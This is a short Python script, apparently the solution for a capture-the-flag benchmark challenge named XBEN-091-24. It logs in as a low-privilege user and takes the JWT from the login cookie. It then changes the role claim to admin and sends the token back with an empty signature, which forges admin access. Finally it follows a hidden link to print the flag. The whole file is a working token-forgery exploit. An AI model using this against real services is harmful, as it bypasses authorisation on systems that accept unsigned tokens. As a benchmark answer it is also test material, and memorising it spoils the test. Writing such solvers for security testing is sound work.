# XBEN-091-24: log in as user:user, tamper the unsigned (alg none) JWT role to admin, follow the hidden /gettheflag link.
import sys, re, json, base64, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k): return None
op = urllib.request.build_opener(NoRedirect)
try:
    op.open(base + '/login', urllib.parse.urlencode({'username': 'user', 'password': 'user'}).encode(), timeout=10)
    print('no redirect'); sys.exit(1)
except urllib.error.HTTPError as e:
    tok = re.search(r'token=([^;]+)', e.headers.get('Set-Cookie', '')).group(1)
b64d = lambda s: base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))
b64e = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=').decode()
hdr, pl = tok.split('.')[:2]
claims = json.loads(b64d(pl)); claims['role'] = 'admin'
forged = '%s.%s.' % (hdr, b64e(json.dumps(claims).encode()))
def get(p):
    return urllib.request.urlopen(urllib.request.Request(base + p, headers={'Cookie': 'token=' + forged}), timeout=10).read().decode()
prof = get('/profile')
link = re.search(r'href="([^"]+)"', prof).group(1)
body = get(link)
m = re.search(r'FLAG\{[^}]+\}', body)
if m:
    print(m.group(0)); sys.exit(0)
print(body); sys.exit(1)
